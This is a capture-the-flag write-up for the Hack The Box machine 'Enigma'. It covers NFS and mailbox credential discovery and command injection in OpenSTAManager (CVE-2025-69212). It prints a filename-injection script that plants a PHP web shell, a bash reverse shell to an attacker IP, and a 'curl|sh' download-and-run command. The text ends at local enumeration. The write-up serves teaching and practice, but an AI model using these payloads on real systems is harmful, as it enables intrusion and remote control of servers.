---
Category: HTB/Machines/Linux
tags:
  - HTB
  - Machine
  - Linux
  - Easy
  - NFS
  - VirtualHosts
  - VHOST
  - Subdomain
  - PasswordReuse
  - OpenSTAManager
  - CVE-2025-69212
  - CommandInjection
  - MySQL
  - Bcrypt
  - Hash
  - Cracking
  - JohnTheRipper
  - CVE-2026-30225
  - OliveTin
---

![](images/Enigma.png)

## Table of Contents

- [Summary](#Summary)
- [Recconnaissance](#Recconnaissance)
    - [Port Scanning](#Port-Scanning)
    - [Enumeration of Port 80/TCP](#Enumeration-of-Port-80TCP)
    - [Enumeration of Port 2049/TCP](#Enumeration-of-Port-2049TCP)
    - [Enumeration of Subdomain mail001.enigma.htb](#Enumeration-of-Subdomain-mail001enigmahtb)
- [Pivoting to Sarah](#Pivoting-to-Sarah)
    - [Password Reuse](#Password-Reuse)
- [Initial Access](#Initial-Access)
    - [Enumeration of Subdomain OpenSTAManager](#Enumeration-of-Subdomain-OpenSTAManager)
    - [CVE-2025-69212: OpenSTAManager OS Command Injection in P7M File Processing](#CVE-2025-69212-OpenSTAManager-OS-Command-Injection-in-P7M-File-Processing)
- [Enumeration (www-data)](#Enumeration-www-data)
- [MySQL Database Enumeration](#MySQL-Database-Enumeration)
- [Privilege Escalation to haris](#Privilege-Escalation-to-haris)
    - [Cracking bcrypt Hash using John the Ripper](#Cracking-bcrypt-Hash-using-John-the-Ripper)
- [user.txt](#usertxt)
- [Enumeration (haris)](#Enumeration-haris)
- [Privilege Escalation to root](#Privilege-Escalation-to-root)
    - [CVE-2026-30225: OliveTin Local Privilege Escalation](#CVE-2026-30225-OliveTin-Local-Privilege-Escalation)
- [root.txt](#roottxt)

## Summary

The box starts with a relatively untypically external attack surface consisting of an `Nginx` web server, several mail services and an anonymously accessible `Network File System` (`NFS`) export. The exposed share contains onboarding documentation with credentials for a newly provisioned employee. These credentials provide access to the internal `Roundcube` webmail instance, where password reuse allows access to another employee's mailbox. Additional credentials recovered from internal email communication grant administrative access to an `OpenSTAManager` instance.

The installed `OpenSTAManager` version is vulnerable to `CVE-2025-69212`, an authenticated operating system command injection in the processing of uploaded `P7M` files. A crafted archive causes the application to execute an injected shell command and write a PHP web shell into a publicly accessible directory, resulting in initial access as `www-data`.

Enumeration of the compromised application reveals database credentials stored inside `config.inc.php`. Access to the local `MySQL` database exposes a `bcrypt` password hash belonging to the local user `haris`. Recovering the plaintext password through an offline dictionary attack allows the session to be upgraded from the web server account to the local user.

For the final `privilege escalation`, a locally bound `OliveTin` service running as `root` is investigated. The active configuration exposes an unauthenticated database backup action whose password argument is interpolated into a shell command. Exploiting `CVE-2026-30225` allows shell metacharacters to escape the quoted argument and execute arbitrary commands as `root`. A SUID-enabled copy of Bash is created and used to obtain a privileged shell.

## Recconnaissance

### Port Scanning

We started the assessment by identifying the externally exposed services and their versions. The scan combined the default `Nmap` script set with service detection to obtain an initial overview of the target and highlight the services that warranted manual enumeration.

```shell
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sC -sV 10.129.23.55
[sudo] password for kali: 
Starting Nmap 7.98 ( https://nmap.org ) at 2026-06-27 21:02 +0200
Nmap scan report for 10.129.23.55
Host is up (0.028s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp  open  pop3     Dovecot pop3d
|_pop3-capabilities: AUTH-RESP-CODE RESP-CODES SASL CAPA STLS PIPELINING UIDL TOP
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      38039/tcp6  mountd
|   100005  1,2,3      52498/udp   mountd
|   100005  1,2,3      57087/tcp   mountd
|   100005  1,2,3      57755/udp6  mountd
|   100021  1,3,4      33485/udp   nlockmgr
|   100021  1,3,4      36175/tcp   nlockmgr
|   100021  1,3,4      38867/tcp6  nlockmgr
|   100021  1,3,4      55351/udp6  nlockmgr
|   100024  1          33437/tcp   status
|   100024  1          39442/udp6  status
|   100024  1          48112/udp   status
|   100024  1          60629/tcp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_imap-capabilities: more have LOGINDISABLEDA0001 capabilities LITERAL+ post-login IMAP4rev1 listed ID OK SASL-IR LOGIN-REFERRALS ENABLE STARTTLS Pre-login IDLE
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
|_imap-capabilities: have more capabilities LITERAL+ post-login IMAP4rev1 listed ID OK AUTH=PLAINA0001 SASL-IR LOGIN-REFERRALS ENABLE Pre-login IDLE
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp  open  ssl/pop3 Dovecot pop3d
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_pop3-capabilities: AUTH-RESP-CODE RESP-CODES SASL(PLAIN) CAPA USER PIPELINING UIDL TOP
|_ssl-date: TLS randomness does not represent time
2049/tcp open  nfs_acl  3 (RPC #100227)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.48 seconds
```

The web server redirected requests to `enigma.htb`. We added it to the local hosts file before continuing with the HTTP service.

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.129.23.55    enigma.htb
```

### Enumeration of Port 80/TCP

The website on port `80/TCP` became the first target for manual web enumeration. At this stage the objective was to identify the underlying technologies and determine whether the corporate landing page exposed functionality beyond static content.

- [http://enigma.htb/](http://enigma.htb/)

A quick fingerprinting pass confirmed that the application was served through `Nginx` and revealed the corporate contact address, but no additional framework or immediately exploitable functionality was identified.

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb http://enigma.htb/
http://enigma.htb/ [200 OK] Country[RESERVED][ZZ], Email[support@enigma.htb], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], IP[10.129.23.55], Script, Title[Enigma Corp — Managed IT Solutions], nginx[1.24.0]
```

![](images/2026-06-27_21-06_80_website.png)

### Enumeration of Port 2049/TCP

Since the main website did not expose an obvious path forward, attention shifted towards the `NFS` service on port `2049/TCP`. Publicly accessible file shares frequently contain internal documents, deployment artefacts or backups that were never intended to be reachable by unauthenticated users. Enumerating the exports revealed a read-only onboarding share available to every client through the wildcard access rule.

```shell
┌──(kali㉿kali)-[~]
└─$ netexec nfs 10.129.23.55 -u '' -p '' --shares
NFS         10.129.23.55    57087  10.129.23.55     [*] Supported NFS versions: (3, 4) (root escape:True)
NFS         10.129.23.55    57087  10.129.23.55     [*] Enumerating NFS Shares
NFS         10.129.23.55    57087  10.129.23.55     UID        Perms    Storage Usage    Share                          Access List    
NFS         10.129.23.55    57087  10.129.23.55     ---        -----    -------------    -----                          -----------    
NFS         10.129.23.55    57087  10.129.23.55     0          r--      6.0GB/8.5GB      /srv/nfs/onboarding            *
```

With anonymous read access confirmed, we mounted the export locally to inspect its contents through the regular filesystem interface.

```shell
┌──(kali㉿kali)-[~]
└─$ sudo mount -t nfs 10.129.23.55:/srv/nfs/onboarding /mnt/enigma
```

Only a single document was stored inside the share, making it the obvious target for further review.

```shell
┌──(kali㉿kali)-[/mnt/enigma]
└─$ ls -la
total 12
drwxr-xr-x 2 root root 4096 Feb 19 20:54 .
drwxr-xr-x 5 root root 4096 Jun 27 21:07 ..
-rw-r--r-- 1 root root 1751 Feb 19 20:53 New_Employee_Access.pdf
```

Reviewing `New_Employee_Access.pdf` disclosed credentials assigned to a newly provisioned employee together with the hostname of the internal webmail service. Onboarding documents are particularly sensitive because they often contain temporary credentials that remain valid until the user completes the initial setup process.

![](images/2026-06-27_21-09_onboarding_pdf_credentials.png)

| Username | Password    |
| -------- | ----------- |
| kevin    | Enigma2024! |

The newly discovered mail hostname was added to the local hosts file before accessing the service.

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.129.23.55    enigma.htb
10.129.23.55    mail001.enigma.htb
```

### Enumeration of Subdomain mail001.enigma.htb

After recovering Kevin's credentials, we tested them against the exposed mail infrastructure identified during the initial port scan. Fingerprinting the virtual host confirmed that it served a `Roundcube` webmail instance.

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb http://mail001.enigma.htb/
http://mail001.enigma.htb/ [200 OK] Bootstrap, Content-Language[en], Cookies[roundcube_sessid], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], HttpOnly[roundcube_sessid], IP[10.129.23.55], JQuery, PasswordField[_pass], RoundCube, Script, Title[Roundcube Webmail :: Welcome to Roundcube Webmail], X-Frame-Options[sameorigin], nginx[1.24.0]
```

The credentials obtained from the onboarding document successfully authenticated to Kevin's mailbox.

![](images/2026-06-27_21-11_subdomain_roundcube_login.png)

Although the mailbox contained only a welcome message, it established a relationship with another employee named Sarah and disclosed her internal email address. This provided a second valid username for targeted authentication attempts.

![](images/2026-06-27_21-12_kevin_welcome_email_from_sarah.png)

The full message confirmed that Sarah worked in the Accounts department and acted as Kevin's onboarding contact.

```shell
Hi Kevin,  
  
Welcome to the team! We're thrilled to have you on board at Enigma Corp.  
  
A little about us â€” Enigma Corp is a mid-sized technology and operations firm specializing in infrastructure management and enterprise solutions. We've been growing rapidly over the past few years and we're excited to have fresh talent joining us.  
  
I'm Sarah from the Accounts department. I'll be your point of contact for any finance-related queries during your onboarding period.  
  
We're still finalizing a few of your onboarding details â€” your system access, equipment setup, and department introductions are all being arranged by the IT team. You should be receiving your access credentials shortly via the company shared drive.  
  
In the meantime, don't hesitate to reach out if you have any questions. We want to make sure your first few days are as smooth as possible.  
  
Looking forward to working with you!  
  
Best regards,  
Sarah  
Accounts Department  
Enigma Corp  
[sarah@enigma.htb](mailto:sarah@enigma.htb)
```

Before testing the newly identified user against additional services, we briefly checked whether Sarah could authenticate through SSH. The server accepted only public key authentication, so the account did not provide direct shell access through the password-based route.

```shell
┌──(kali㉿kali)-[~]
└─$ ssh sarah@enigma.htb
The authenticity of host 'enigma.htb (10.129.23.55)' can't be established.
ED25519 key fingerprint is: SHA256:OZNUeTZ9jastNKKQ1tFXatbeOZzSFg5Dt7nhwhjorR0
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:20: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'enigma.htb' (ED25519) to the list of known hosts.
sarah@enigma.htb: Permission denied (publickey).
```

## Pivoting to Sarah

### Password Reuse

The password recovered from the onboarding document appeared to be a temporary company-wide credential rather than a value unique to Kevin. Reusing the same password against Sarah's mailbox succeeded, demonstrating that the initial password had been shared or reused across multiple employee accounts.

| Username | Password    |
| -------- | ----------- |
| sarah    | Enigma2024! |

Sarah's mailbox contained a more valuable message from the IT department. The email disclosed the hostname and administrative credentials for an internal support application.

![](images/2026-06-27_21-15_sarah_email_from_it.png)

The message showed that the administrator account was intended as a temporary onboarding workaround until a dedicated account could be created.

```shell
Hi Sarah,  
  
Apologies for the delay. I have provisioned your access. Please find the details below:  
  
URL: [http://support_001.enigma.htb](http://support_001.enigma.htb/)  
Username: admin  
Password: Ne3s4rtars78s  
  
Note: I will create a dedicated account for you shortly, for now you can use the admin account to get started.  
  
Regards,  
IT Support  
Enigma Corp
```

The disclosed application credentials were recorded for the next phase of the assessment.

| Username | Password      |
| -------- | ------------- |
| admin    | Ne3s4rtars78s |

The support portal hostname was added to the local hosts file so that the corresponding virtual host could be accessed directly.

```shell
┌──(kali㉿kali)-[~]
└─$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali
10.129.23.55    enigma.htb
10.129.23.55    mail001.enigma.htb
10.129.23.55    support_001.enigma.htb
```


## Initial Access
### Enumeration of Subdomain OpenSTAManager

The recovered credentials referenced `support_001.enigma.htb`. With administrative access already available, the next objective was to identify the underlying product and compare its version against publicly disclosed vulnerabilities.

- [http://support_001.enigma.htb/](http://support_001.enigma.htb/)

Fingerprinting the application identified the portal as `OpenSTAManager`, an open-source platform for technical support, asset management and invoicing.

```shell
┌──(kali㉿kali)-[~]
└─$ whatweb http://support_001.enigma.htb/
http://support_001.enigma.htb/ [200 OK] Cookies[PHPSESSID], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)], IP[10.129.23.55], Meta-Author[DevCode s.r.l.], PasswordField[password], Script[text/javascript], Title[Login], X-UA-Compatible[IE=edge], nginx[1.24.0
```

The credentials recovered from Sarah's mailbox provided immediate access to the administrative dashboard.

![](images/2026-06-27_21-17_subdomain_openstamanager_login.png)

The dashboard disclosed version `2.9.8` on the bottom right, which was sufficiently precise to correlate the installation with known security advisories.

![](images/2026-06-27_21-18_openstamanager_admin_dashboard.png)

| Version                   |
| ------------------------- |
| Version 2.9.8 (5ff39df9b) |

### CVE-2025-69212: OpenSTAManager OS Command Injection in P7M File Processing

Research into the installed version identified `CVE-2025-69212`, an authenticated operating system command injection vulnerability in the processing of uploaded `P7M` files. The affected workflow extracts archive entries and later incorporates their filenames into a shell command without applying adequate shell escaping. An attacker-controlled filename can therefore break out of the intended command syntax and append arbitrary operating system commands that execute with the privileges of the web server.

- [https://github.com/devcode-it/openstamanager/security/advisories/GHSA-25fp-8w8p-mx36](https://github.com/devcode-it/openstamanager/security/advisories/GHSA-25fp-8w8p-mx36)
- [https://github.com/lukasz-rybak/CVE-2025-69212](https://github.com/lukasz-rybak/CVE-2025-69212)

To exploit the issue, we created a ZIP archive containing a file whose name included shell metacharacters. The value started as an apparently valid `.p7m` filename, closed the vulnerable quoted context with a double quote, executed a command through semicolon separators and finally restored a plausible suffix with `echo`. The injected command wrote a compact PHP web shell into the application's public `files` directory.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/files]
└─$ cat malicious_zip.py 
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

Executing the Python script generated the crafted archive with the malicious entry name intact.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/files]
└─$ python3 malicious_zip.py 
```

A directory listing confirmed that `exploit.zip` had been created successfully and was ready for upload.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/files]
└─$ ls -la
total 12
drwxrwxr-x 1 kali kali  100 Jun 27 21:35 .
drwxrwxr-x 1 kali kali   40 Jun 27 20:50 ..
-rw-rw-r-- 1 kali kali  281 Jun 27 21:35 exploit.zip
-rw-rw-r-- 1 kali kali  247 Jun 27 21:35 malicious_zip.py
-rw-r--r-- 1 kali kali 1751 Jun 27 21:09 New_Employee_Access.pdf
```

The vulnerable upload workflow was exposed through the sales invoice functionality, so we first created an invoice that could accept an attachment.

![](images/2026-06-27_21-37_openstamanager_sales_invoice.png)

A corresponding customer record was created to satisfy the application's required invoice fields.

![](images/2026-06-27_21-38_openstamanager_fake_customer.png)

Uploading the crafted archive caused the vulnerable `P7M` processing routine to interpret the filename as part of a shell command. The injected command consequently created `SHELL.php` inside the web-accessible files directory.

![](images/2026-06-27_21-39_openstamanager_upload_exploit.png)

Requesting the web shell with the `id` command confirmed arbitrary command execution as `www-data`, the account used by the web server.

```shell
┌──(kali㉿kali)-[~]
└─$ curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

While the PHP shell was sufficient for individual commands, an interactive session was more practical for post-exploitation. We therefore prepared a small Bash payload that connected back to the attack host.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/serve]
└─$ cat x 
#!/bin/bash
bash -c '/bin/bash -i >& /dev/tcp/10.10.16.240/9001 0>&1'
```

The payload was hosted through a temporary Python web server so that it could be retrieved by the target.

```shell
┌──(kali㉿kali)-[/mnt/…/HTB/Machines/Enigma/serve]
└─$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

The PHP shell was instructed to download the script and pipe it directly into `sh`. URL encoding was used for the embedded space character inside the `c` parameter.

```shell
┌──(kali㉿kali)-[~]
└─$ curl "http://support_001.enigma.htb/files/SHELL.php?c=curl%2010.10.16.240/x|sh"
```

The incoming HTTP request confirmed that the target retrieved the payload successfully.

```shell
10.129.23.55 - - [27/Jun/2026 21:45:13] "GET /x HTTP/1.1" 200 -
```

A listener received the reverse connection and provided an interactive shell as `www-data`.

```shell
┌──(kali㉿kali)-[~]
└─$ nc -lnvp 9001
listening on [any] 9001 ...
connect to [10.10.16.240] from (UNKNOWN) [10.129.23.55] 37014
bash: cannot set terminal process group (1515): Inappropriate ioctl for device
bash: no job control in this shell
www-data@enigma:~/html/openstamanager/files$
```

The initial shell lacked terminal handling and job control. We upgraded it with Python's `pty` module, suspended the session temporarily and restored the local terminal settings before exporting a suitable terminal type.

```shell
www-data@enigma:~/html/openstamanager/files$ python3 -c 'import pty;pty.spawn("/bin/bash")'
<les$ python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@enigma:~/html/openstamanager/files$ ^Z
zsh: suspended  nc -lnvp 9001
                                                                                                                                                                                                                                                                                                                                                                                                                                          
┌──(kali㉿kali)-[~]
└─$ stty raw -echo;fg
[1]  + continued  nc -lnvp 9001

www-data@enigma:~/html/openstamanager/files$ 
www-data@enigma:~/html/openstamanager/files$ export XTERM=xterm
www-data@enigma:~/html/openstamanager/files$
```

## Enumeration (www-data)

With the foothold established, local enumeration started by identifying accounts configured with an interactive Bash shell. Apart from `root`, only the user `haris` matched this criterion, making that account the most likely target for lateral movement.

```shell
<stamanager/files$ cat /etc/passwd | grep "/bin/bash"                        
root:x:0:0:root:/root:/bin/bash
haris:x:1000:1000:,,,:/home/haris:/bin/bash
```

Since the current shell originated from the web application, its installation directory was inspected next. Complete application deployments frequently expose configuration files, backend credentials and other secrets that are not available through the frontend.

```shell
www-data@enigma:~/html/openstamanager$ ls -la
total 2620
drwxr-xr-x  18 www-data www-data   4096 Jun 23 14:14 .
drwxr-xr-x   5 root     root       4096 Jun 23 14:14 ..
-rw-r--r--   1 www-data www-data    166 Dec 23  2025 .editorconfig
-rw-r--r--   1 www-data www-data   3181 Dec 23  2025 .gitattributes
-rw-r--r--   1 www-data www-data   1151 Dec 23  2025 .gitignore
-rw-r--r--   1 www-data www-data   3270 Dec 23  2025 .htaccess
-rw-r--r--   1 www-data www-data  99021 Dec 23  2025 .php-cs-fixer.cache
-rw-r--r--   1 www-data www-data    605 Dec 23  2025 .php-cs-fixer.php
-rw-r--r--   1 www-data www-data    603 Dec 23  2025 .sami
drwxr-xr-x   2 www-data www-data   4096 Jun 23 14:14 .yarn
-rw-r--r--   1 www-data www-data     25 Dec 23  2025 .yarnrc.yml
-rw-r--r--   1 www-data www-data 116107 Dec 23  2025 CHANGELOG.md
-rw-r--r--   1 www-data www-data    444 Dec 23  2025 FUNDING.yml
-rw-r--r--   1 www-data www-data  34930 Dec 23  2025 KNOWN-ISSUES.md
-rw-r--r--   1 www-data www-data  35149 Dec 23  2025 LICENSE
-rw-r--r--   1 www-data www-data  11321 Dec 23  2025 README.md
-rw-r--r--   1 www-data www-data     10 Dec 23  2025 REVISION
-rw-r--r--   1 www-data www-data    106 Dec 23  2025 SECURITY.md
-rw-r--r--   1 www-data www-data      5 Dec 23  2025 VERSION
-rw-r--r--   1 www-data www-data  21201 Dec 23  2025 actions.php
-rw-r--r--   1 www-data www-data   3203 Dec 23  2025 add.php
-rw-r--r--   1 www-data www-data   4845 Dec 23  2025 ajax.php
-rw-r--r--   1 www-data www-data    989 Dec 23  2025 ajax_complete.php
-rw-r--r--   1 www-data www-data  10198 Dec 23  2025 ajax_dataload.php
-rw-r--r--   1 www-data www-data   1130 Dec 23  2025 ajax_search.php
-rw-r--r--   1 www-data www-data   1553 Dec 23  2025 ajax_select.php
drwxr-xr-x   2 www-data www-data   4096 Jun 23 14:14 api
drwxr-xr-x   4 www-data www-data   4096 Jun 23 14:14 assets
-rw-r--r--   1 www-data www-data 257617 Dec 23  2025 checksum.json
-rw-r--r--   1 www-data www-data   8903 Dec 23  2025 composer.json
-rw-r--r--   1 www-data www-data 371983 Feb 18 18:55 composer.lock
drwxr-xr-x   2 www-data www-data   4096 Jun 23 14:14 config
-rw-r--r--   1 www-data www-data   2065 Dec 23  2025 config.example.php
-rw-r--r--   1 www-data www-data   2044 Feb 18 19:29 config.inc.php
-rw-r--r--   1 www-data www-data   2061 Feb 18 19:06 config.php
-rw-r--r--   1 www-data www-data   4175 Dec 23  2025 controller.php
-rw-r--r--   1 www-data www-data  11158 Dec 23  2025 core.php
-rw-r--r--   1 www-data www-data   6735 Dec 23  2025 cron.php
-rw-r--r--   1 www-data www-data  23864 Dec 23  2025 editor.php
drwxr-xr-x  17 www-data www-data   4096 Jun 27 19:40 files
-rw-r--r--   1 www-data www-data  26509 Dec 23  2025 gulpfile.js
drwxr-xr-x   5 www-data www-data   4096 Jun 23 14:14 include
-rw-r--r--   1 www-data www-data  11137 Dec 23  2025 index.php
-rw-r--r--   1 www-data www-data  10011 Dec 23  2025 info.php
drwxr-xr-x   2 www-data www-data   4096 Jun 23 14:14 lib
drwxr-xr-x   5 www-data www-data   4096 Jun 23 14:14 locale
-rw-r--r--   1 www-data www-data   5765 Dec 23  2025 log.php
drwxr-xr-x   2 www-data www-data   4096 Jun 23 14:14 logs
-rw-r--r--   1 www-data www-data  11278 Dec 23  2025 mail.php
-rw-r--r--   1 www-data www-data    577 Feb 18 19:20 manifest.json
-rw-r--r--   1 www-data www-data 264902 Dec 22  2025 mariadb_10_x.json
drwxr-xr-x  87 www-data www-data   4096 Jun 23 14:14 modules
-rw-r--r--   1 www-data www-data  61533 Dec 23  2025 modules.json
-rw-r--r--   1 www-data www-data 268220 Dec 23  2025 mysql.json
-rw-r--r--   1 www-data www-data 268221 Dec 22  2025 mysql_8_3.json
drwxr-xr-x 702 www-data www-data  24576 Jun 23 14:14 node_modules
-rw-r--r--   1 www-data www-data   1957 Dec 23  2025 oauth2.php
-rw-r--r--   1 www-data www-data   2280 Dec 23  2025 oauth2_login.php
-rw-r--r--   1 www-data www-data   3639 Dec 23  2025 package.json
-rw-r--r--   1 www-data www-data   1950 Dec 23  2025 pdfgen.php
drwxr-xr-x  32 www-data www-data   4096 Jun 23 14:14 plugins
-rw-r--r--   1 www-data www-data   3823 Dec 23  2025 publiccode.yml
-rw-r--r--   1 www-data www-data    728 Dec 23  2025 rector.php
-rw-r--r--   1 www-data www-data  10625 Dec 23  2025 reset.php
-rw-r--r--   1 www-data www-data  20027 Dec 23  2025 settings.json
-rw-r--r--   1 www-data www-data  12933 Dec 23  2025 shared_editor.php
-rw-r--r--   1 www-data www-data   2124 Dec 23  2025 shortcuts.php
drwxr-xr-x  15 www-data www-data   4096 Jun 23 14:14 src
drwxr-xr-x  34 www-data www-data   4096 Jun 23 14:14 templates
-rw-r--r--   1 www-data www-data  36448 Dec 23  2025 token_login.php
drwxr-xr-x   3 www-data www-data   4096 Jun 23 14:14 update
drwxr-xr-x  49 www-data www-data   4096 Jun 23 14:14 vendor
-rw-r--r--   1 www-data www-data   3645 Dec 23  2025 view.php
-rw-r--r--   1 www-data www-data  29246 Dec 23  2025 views.json
-rw-r--r--   1 www-data www-data 351654 Feb 18 18:57 yarn.lock
```

Among the application files, `config.inc.php` immediately stood out because PHP applications commonly store their database connection parameters in a central configuration file. Reading it disclosed the local `MySQL` hostname, database name and a dedicated database credential pair.

```shell
www-data@enigma:~/html/openstamanager$ cat config.inc.php
<?php

/*
 * OpenSTAManager: il software gestionale open source per l'assistenza tecnica e la fatturazione
 * Copyright (C) DevCode s.r.l.
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program. If not, see <https://www.gnu.org/licenses/>.
 */

// Impostazioni di base per l'accesso al database
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
// $port = '|port|';
$db_options = [
    // 'sort_buffer_size' => '2M',
];

// Tema selezionato per il front-end
$theme = 'default';

// Impostazioni di sicurezza
$redirectHTTPS = false; // Redirect automatico delle richieste da HTTP a HTTPS
$disableCSRF = true; // Protezione contro CSRF

// Impostazioni di debug
$debug = false;

$disable_hooks = false;

// Permette di accedere solo con un ip (da utilizzare per manutenzione)
$maintenance_ip = '';

// Personalizzazione dei gestori dei tag personalizzati
$HTMLWrapper = null;
$HTMLHandlers = [];
$HTMLManagers = [];

// Lingua del progetto (per la traduzione e la conversione numerica)
$lang = 'en_GB';
// Personalizzazione della formattazione di timestamp, date e orari
$formatter = [
    'timestamp' => 'd/m/Y H:i',
    'date' => 'd/m/Y',
    'time' => 'H:i',
    'number' => [
        'decimals' => ',',
        'thousands' => '',
    ],
];

// Ulteriori file CSS e JS da includere
$assets = [
    'css' => [],
    'print' => [],
    'js' => [],
];

// Configura il limite di tempo di esecuzione del file cron.php
$php_time_limit = '';
```

The recovered database credentials were recorded for local authentication against the backend service.

| Username | Password     |
| -------- | ------------ |
| brollin  | Fri3nds@9099 |

Listening sockets were enumerated to identify services that were restricted to the loopback interface and therefore absent from the external port scan. Two entries were particularly relevant: `MySQL` on `127.0.0.1:3306` and an unknown service on `127.0.0.1:1337`. Local binding reduced the external attack surface but offered no protection once command execution on the host had already been obtained.

```shell
www-data@enigma:~/html/openstamanager/files$ ss -tulpn
Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:PortProcess                                                 
udp   UNCONN 0      0         127.0.0.54:53         0.0.0.0:*                                                           
udp   UNCONN 0      0      127.0.0.53%lo:53         0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:68         0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:111        0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:49483      0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:49485      0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:33485      0.0.0.0:*                                                           
udp   UNCONN 0      0          127.0.0.1:852        0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:48112      0.0.0.0:*                                                           
udp   UNCONN 0      0            0.0.0.0:52498      0.0.0.0:*                                                           
udp   UNCONN 0      0               [::]:34567         [::]:*                                                           
udp   UNCONN 0      0               [::]:55351         [::]:*                                                           
udp   UNCONN 0      0               [::]:111           [::]:*                                                           
udp   UNCONN 0      0               [::]:57755         [::]:*                                                           
udp   UNCONN 0      0               [::]:39442         [::]:*                                                           
udp   UNCONN 0      0               [::]:55906         [::]:*                                                           
tcp   LISTEN 0      4096         0.0.0.0:44285      0.0.0.0:*                                                           
tcp   LISTEN 0      4096         0.0.0.0:50447      0.0.0.0:*                                                           
tcp   LISTEN 0      64           0.0.0.0:36175      0.0.0.0:*                                                           
tcp   LISTEN 0      4096       127.0.0.1:1337       0.0.0.0:*                                                           
tcp   LISTEN 0      4096         0.0.0.0:57087      0.0.0.0:*                                                           
tcp   LISTEN 0      4096   127.0.0.53%lo:53         0.0.0.0:*                                                           
tcp   LISTEN 0      4096      127.0.0.54:53         0.0.0.0:*                                                           
tcp   LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*                                                           
tcp   LISTEN 0      100          0.0.0.0:143        0.0.0.0:*                                                           
tcp   LISTEN 0      64           0.0.0.0:2049       0.0.0.0:*                                                           
tcp   LISTEN 0      4096         0.0.0.0:22         0.0.0.0:*                                                           
tcp   LISTEN 0      4096         0.0.0.0:111        0.0.0.0:*                                                           
tcp   LISTEN 0      100          0.0.0.0:110        0.0.0.0:*                                                           
tcp   LISTEN 0      511          0.0.0.0:80         0.0.0.0:*    users:(("nginx",pid=1545,fd=5),("nginx",pid=1544,fd=5))
tcp   LISTEN 0      70         127.0.0.1:33060      0.0.0.0:*                                                           
